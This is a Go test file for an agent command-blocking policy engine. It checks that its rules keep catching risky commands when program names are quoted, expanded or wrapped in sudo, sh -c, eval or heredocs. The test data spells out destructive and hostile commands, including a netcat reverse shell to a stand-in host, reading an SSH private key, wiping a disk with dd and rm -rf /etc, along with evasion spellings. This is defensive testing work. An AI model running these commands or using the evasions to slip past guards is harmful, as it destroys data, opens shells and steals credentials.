package policy

import (
	"slices"
	"strings"
	"testing"

	"github.com/AI-AgentLens/agentshield/internal/normalize"
	"github.com/AI-AgentLens/agentshield/internal/ossbuild"
	"github.com/AI-AgentLens/agentshield/internal/shellparse"
)

// The receipt with an `action:` rule loaded (ADR-033, "The program's name"):
// the decision is never lower, and it loses no rule and no taxonomy node that
// the same rule written as `structural:` keeps. For a program named through an
// expansion, which `structural:` does not read, it loses none at all. A
// decision the rule raises is the exception every raise is: the record then
// names the rules that decided it.
//
// A quoted name (`sudo "gh" …`) is where both kinds lose names: the rule fires
// on the command as written, the shipped text rules only in the reading that
// takes the quotes off, and the engine keeps the as-written receipt on a BLOCK
// tie. That is the engine's tie rule, not this key (ADR-033, Limits).

// receiptCommands are true positives of shipped rules: a program, and the rest
// of the command.
var receiptCommands = [][2]string{
	{"git", " push --force origin main"},
	{"rm", " -rf /etc"},
	{"npm", " publish"},
	{"kubectl", " delete namespace prod"},
	{"chmod", " 4755 /usr/local/bin/app"},
	{"crontab", " -r"},
	{"docker", " run --privileged -v /:/host alpine"},
	{"terraform", " destroy -auto-approve"},
	{"dd", " if=/dev/zero of=/dev/sda"},
	{"nc", " -e /bin/sh host.example 4444"},
	{"gh", " repo delete o/r --yes"},
	{"cat", " /srv/u/.ssh/id_rsa"},
}

// receiptSpellings are ways to name a program; x is its name. The ones with
// an expansion or a quote are resolved by a further reading of the command.
var receiptSpellings = []string{
	`x`, `./x`, `bin/x`, `/usr/bin/x`, `~/bin/x`,
	`$HOME/bin/x`, `${HOME}/bin/x`, `"$HOME"/bin/x`, `"$HOME/bin/x"`, `$D/x`, `"$D/x"`, `$(pwd)/x`,
	`"x"`, `'x'`, `"./x"`, `"/usr/bin/x"`,
	`x.exe`, `./x.exe`, `$HOME/bin/x.exe`,
}

// receiptCarriers are what the command stands in, at the @.
var receiptCarriers = []string{`@`, `sudo @`, `env @`, `sh -c '@'`}

// receiptEngines are an engine of the shipped rules, and one per extra rule on
// top of them.
func receiptEngines(t *testing.T, extra ...string) []*Engine {
	t.Helper()
	// Some of the commands above are stopped by premium rules alone.
	ossbuild.SkipPremiumSized(t)
	shipped := loadAllRules(t)
	engines := []*Engine{actionEngine(t, &Policy{Defaults: Defaults{Decision: DecisionAudit}, Rules: shipped})}
	for _, rule := range extra {
		pol := actionPolicy(t, rule)
		pol.Rules = append(slices.Clone(shipped), pol.Rules...)
		engines = append(engines, actionEngine(t, pol))
	}
	return engines
}

// receiptOf evaluates cmd as the hook does.
func receiptOf(e *Engine, cmd string) EvalResult {
	n := normalize.NormalizeCommand(cmd, "/work")
	return e.EvaluateWithParsedCwd(cmd, n.Paths, n.Parsed, "/work")
}

// receiptLost is what the receipt without names and the receipt with does not.
func receiptLost(without, with EvalResult) []string {
	var lost []string
	for _, pair := range [][2][]string{{without.TriggeredRules, with.TriggeredRules}, {without.TaxonomyRefs, with.TaxonomyRefs}} {
		for _, s := range pair[0] {
			if !slices.Contains(pair[1], s) {
				lost = append(lost, s)
			}
		}
	}
	return lost
}

// everyReceiptProgram matches every use of every program above, so it fires in
// whatever reading first reads the name.
func everyReceiptProgram(decision string) string {
	var names []string
	for _, c := range receiptCommands {
		names = append(names, c[0])
	}
	return strings.Replace(actionRule("probe", `{executable: [`+strings.Join(names, ", ")+`]}`), "BLOCK", decision, 1)
}

func TestActionRule_ReceiptKeepsTheOtherRules(t *testing.T) {
	rule := everyReceiptProgram("BLOCK")
	engines := receiptEngines(t, rule, everyReceiptProgram("AUDIT"), strings.Replace(rule, "action:", "structural:", 1))
	without, block, audit, twin := engines[0], engines[1], engines[2], engines[3]
	rows, named, unread, tied, quotedRelative := 0, 0, 0, 0, 0
	for _, c := range receiptCommands {
		if r := receiptOf(without, c[0]+c[1]); r.Decision != DecisionBlock || len(r.TaxonomyRefs) == 0 {
			t.Errorf("control: %q is no longer stopped by a shipped rule with a node: %v %v", c[0]+c[1], r.Decision, r.TriggeredRules)
		}
		for _, spelling := range receiptSpellings {
			for _, carrier := range receiptCarriers {
				if strings.Contains(spelling, "'") {
					carrier = strings.ReplaceAll(carrier, "'", `"`)
				}
				cmd := strings.Replace(carrier, "@", strings.Replace(spelling, "x", c[0], 1)+c[1], 1)
				rows++
				want := receiptOf(without, cmd)
				if want.Decision == DecisionBlock {
					named++
				}
				got := receiptOf(block, cmd)
				if got.Decision != DecisionBlock && strings.Contains(spelling, "$") && (carrier == "sudo @" || carrier == "env @" || !dryRunReads) {
					unread++ // no reading resolves the name (ADR-033, Limits)
				} else if got.Decision != DecisionBlock {
					t.Errorf("%q: %s with a BLOCK rule on its program", cmd, got.Decision)
				}
				if lost := receiptLost(want, got); want.Decision == got.Decision && len(lost) > 0 {
					// Only what the structural twin loses too, and never for
					// a name with an expansion, which the twin does not read.
					byTwin := receiptLost(want, receiptOf(twin, cmd))
					beyond := slices.DeleteFunc(slices.Clone(lost), func(s string) bool { return slices.Contains(byTwin, s) })
					if spelling == `"./x"` {
						// The twin does not read a relative path as the tool,
						// so it keeps what this rule loses on the tie (Limits).
						quotedRelative++
					} else if len(beyond) > 0 || strings.ContainsAny(spelling, "$~") {
						t.Errorf("%q: a BLOCK action rule takes %v off the receipt, which names %v; the structural twin loses %v", cmd, lost, got.TriggeredRules, byTwin)
					}
					tied++
				}
				got = receiptOf(audit, cmd)
				if lost := receiptLost(want, got); got.Decision != want.Decision || len(lost) > 0 {
					t.Errorf("%q: with an AUDIT action rule %s became %s, without %v", cmd, want.Decision, got.Decision, lost)
				}
			}
		}
	}
	// Waiting must not cost the action rule its own place on a receipt.
	for _, cmd := range []string{`git push --force origin main`, `$HOME/bin/git push --force origin main`, `~+/git push --force origin main`, `sudo ~+/git push --force origin main`} {
		if !dryRunReads && cmd != `git push --force origin main` {
			continue // only the dry run shows these names to the shipped rule (#5364)
		}
		if got := receiptOf(block, cmd).TriggeredRules; len(got) < 2 || !slices.Contains(got, "probe") {
			t.Errorf("%q: the receipt names %v, want the action rule beside the shipped one", cmd, got)
		}
	}
	// A row the shipped rules do not stop shows only that the rule raises.
	// Measured 2026-12-24: 560, and 436 without the dry run, as on Windows.
	if rows < 900 || named < 350 {
		t.Errorf("%d rows, %d of them stopped by a shipped rule: the table lost some", rows, named)
	}
	if unread < 100 {
		t.Errorf("only %d rows with a name no reading resolves, 146 on 2026-12-24: correct the limit in ADR-033", unread)
	}
	// The tie is real and bounded: it must not grow unnoticed, and a fix of the
	// engine's tie rule (#5544) should bring it to 0 here.
	if dryRunReads && tied > 150 {
		t.Errorf("%d rows lose a name on a BLOCK tie, as the structural twin does: more than the quoted names explain", tied)
	}
	if quotedRelative > 12 {
		t.Errorf("%d rows of a quoted relative path lose a name the twin keeps, 9 on 2026-12-24: correct the limit in ADR-033", quotedRelative)
	}
	t.Logf("%d rows, %d of them stopped by a shipped rule, %d with a name no reading resolves, %d lose a name on a BLOCK tie (%d of them a quoted relative path, which the twin keeps)", rows, named, unread, tied, quotedRelative)
}

// TestActionRule_ReceiptKnownGap: a backslash in the name inside a carrier's
// text is read by a further reading that action rules do not wait for. A
// structural rule loses the same names on the same command, action rules or
// not: it is the engine's tie rule, not this key (ADR-033, Limits).
func TestActionRule_ReceiptKnownGap(t *testing.T) {
	if !dryRunReads {
		t.Skip("the further reading is the dry run")
	}
	rule := everyReceiptProgram("BLOCK")
	engines := receiptEngines(t, rule, strings.Replace(rule, "action:", "structural:", 1))
	const cmd = `sh -c '\dd if=/dev/zero of=/dev/sda'`
	without := receiptOf(engines[0], cmd)
	if without.Decision != DecisionBlock {
		t.Fatalf("control: %q is no longer stopped: %v", cmd, without.TriggeredRules)
	}
	for i, kind := range []string{"action", "structural"} {
		if lost := receiptLost(without, receiptOf(engines[i+1], cmd)); len(lost) == 0 {
			t.Errorf("%s: %q keeps every rule now. Move it into the table above, and correct the limit in ADR-033", kind, cmd)
		}
	}
}

// TestActionRule_AddsNoEvaluation: waiting is a matter of which reading a match
// counts in, never of one more reading.
func TestActionRule_AddsNoEvaluation(t *testing.T) {
	bare := actionEngine(t, actionPolicy(t, "- {id: s, decision: BLOCK, reason: r, match: {structural: {executable: other}}}\n"))
	e := actionEngine(t, actionPolicy(t, actionRule("r", `{executable: tool, args_at: {1: a}}`)))
	evaluations := func(e *Engine, cmd string) (n int) {
		fullEvaluationSeen = func() { n++ }
		defer func() { fullEvaluationSeen = nil }()
		e.Evaluate(cmd, nil)
		return n
	}
	for cmd, want := range map[string]bool{
		`tool a`:                true,
		`sudo "tool" a`:         true,
		`sudo $D/tool a`:        false,
		`sudo "$HOME/x/tool" a`: false,
		`"tool" b`:              false,
	} {
		if got, plain := evaluations(e, cmd), evaluations(bare, cmd); got > plain {
			t.Errorf("%q: %d evaluations, %d without the action rule", cmd, got, plain)
		}
		if fires(e, "r", cmd) != want {
			t.Errorf("%q: fired=%v", cmd, !want)
		}
	}
}

// TestActionRule_AWaitingBlockDoesNotHideAnother: a rule is a list of blocks,
// and any block that matches fires it. A block that matches only through a
// name that waits must not end the search: here the other block matches the
// bare `tool` outright, whichever comes first (review, 2026-12-24).
func TestActionRule_AWaitingBlockDoesNotHideAnother(t *testing.T) {
	const cmd = `tool bb | sudo $HOME/tool aa`
	for _, blocks := range []string{
		`[{executable: tool, args_any: [aa]}, {executable: tool, args_any: [bb]}]`,
		`[{executable: tool, args_any: [bb]}, {executable: tool, args_any: [aa]}]`,
	} {
		if !fires(actionEngine(t, actionPolicy(t, actionRule("r", blocks))), "r", cmd) {
			t.Errorf("%s: %q does not fire the rule", blocks, cmd)
		}
	}
	// The control: alone, the block that waits does not fire here, because no
	// reading resolves a name behind sudo (ADR-033, Limits).
	if fires(actionEngine(t, actionPolicy(t, actionRule("r", `{executable: tool, args_any: [aa]}`))), "r", cmd) {
		t.Errorf("%q fires the waiting block alone: this test no longer shows the order", cmd)
	}
}

// TestActionRule_NeverBehindStructural: where the same rule written as
// `structural:` stops a command, the action rule stops it. A match on a quoted
// name once waited for the reading that takes the quotes off, and that reading
// does not always come (a quoted wrapper option, an upper-case shell name, a
// quoted word in a later statement): 192 of 1,655 rows fell behind in review.
// A quoted name is decided at once now, as `structural:` decides it. The
// program is made up; nothing but the two rules can decide.
func TestActionRule_NeverBehindStructural(t *testing.T) {
	names := []string{`"tool"`, `'tool'`, `tool`, `tool""`, `"tool"""`, `'tool'""`, `\tool`, `"/usr/bin/tool"`, `$'tool'`}
	carriers := []string{
		`@ a`, `sudo @ a`, `sudo -u root @ a`, `env X=1 @ a`, `nohup @ a &`, `timeout 5 @ a`, `X=1 @ a`, `( @ a )`, `{ @ a; }`, `! @ a`,
		`if true; then @ a; fi`, `for i in 1 2; do @ a; done`, `case x in x) @ a;; esac`, `f() { @ a; }; f`, `echo b | @ a`, `@ a | cat`,
		`"ls"; @ a`, `"ls" && tool a`, `tool a; "ls"`, `tool a "ls"`, `"$H/x" b; @ a`, `$( @ a )`, `cat <( @ a )`, `command @ a`, `exec @ a`,
		`time @ a`, `noglob @ a`, `xargs @ a`, `find . -exec @ a \;`, `@ a > out`, "@ \\\n a", "echo \"# c\"\n@ a", `@${IFS}a`,
		"bash <<EOF\n@ a\nEOF", "bash <<'EOF'\n@ a\nEOF",
		`sh -c '@ a'`, `sh -c "@ a"`, `bash -c $'@ a'`, `zsh -c '@ a'`, `eval '@ a'`, `eval "@ a"`, `eval @ a`, `su -c '@ a'`, `trap '@ a' EXIT`,
		`echo '@ a' | bash`, `echo "@ a" | sh`, `printf '%s' '@ a' | sh`, `bash -s <<< '@ a'`, `bash < <(echo '@ a')`, `env -S '@ a'`,
		`sudo sh -c '@ a'`, `sh -c 'sudo @ a'`, `sh -c 'cd /x && @ a'`, `"sh" -c '@ a'`, `"sudo" sh -c '@ a'`, `bash -c "bash -c '@ a'"`,
		`bash -c 'bash -c "bash -c \"@ a\""'`, `watch '@ a'`, `ssh h '@ a'`, `find . -exec sh -c '@ a' \;`, `xargs sh -c '@ a'`,
		// The carriers the review found: a quoted wrapper option or value, an
		// upper-case shell name, and a quoted word in a later statement.
		`sudo "-u" root @ a`, `sudo '-u' 'root' @ 'a'`, `timeout "5" @ a`, `'timeout' '5' @ 'a'`, `env "X=1" @ a`, `env "-i" @ a`, `nice "-n" 5 @ a`,
		"BASH <<E\n@ a\nE", `SH -c '@ a'`, `su "-c" '@ a'`, `@ a; sudo "-u" root "ls"`, `@ a; 'env' '-i' 'ls' 'b'`, `"ls" "-l"; sudo "-n" @ a`,
	}
	action := actionEngine(t, actionPolicy(t, actionRule("r", `{executable: tool}`)))
	structural := actionEngine(t, actionPolicy(t, strings.Replace(actionRule("r", `{executable: tool}`), "action:", "structural:", 1)))
	rows, stopped, quoted := 0, 0, 0
	for _, carrier := range carriers {
		at := strings.Index(carrier, "@")
		for _, name := range names {
			if at >= 0 && strings.Count(carrier[:at], `"`)%2 == 1 {
				name = strings.ReplaceAll(name, `"`, `\"`)
			}
			if at >= 0 && strings.Count(carrier[:at], `'`)%2 == 1 && strings.Contains(name, `'`) {
				continue // another command: the quote would end the carrier's
			}
			cmd := strings.Replace(carrier, "@", name, 1)
			rows++
			if !fires(structural, "r", cmd) {
				continue
			}
			stopped++
			if shellparse.FoldQuotedCommandWordsInPayloads(cmd) != "" {
				quoted++
			}
			if !fires(action, "r", cmd) {
				t.Errorf("%q: structural: stops it and action: does not", cmd)
			}
		}
	}
	if stopped < 380 || quoted < 150 {
		t.Errorf("%d rows: structural stops %d, %d of them with a quoted command word: the table lost some", rows, stopped, quoted)
	}
	t.Logf("%d rows, structural stops %d, %d of them with a quoted command word", rows, stopped, quoted)
}
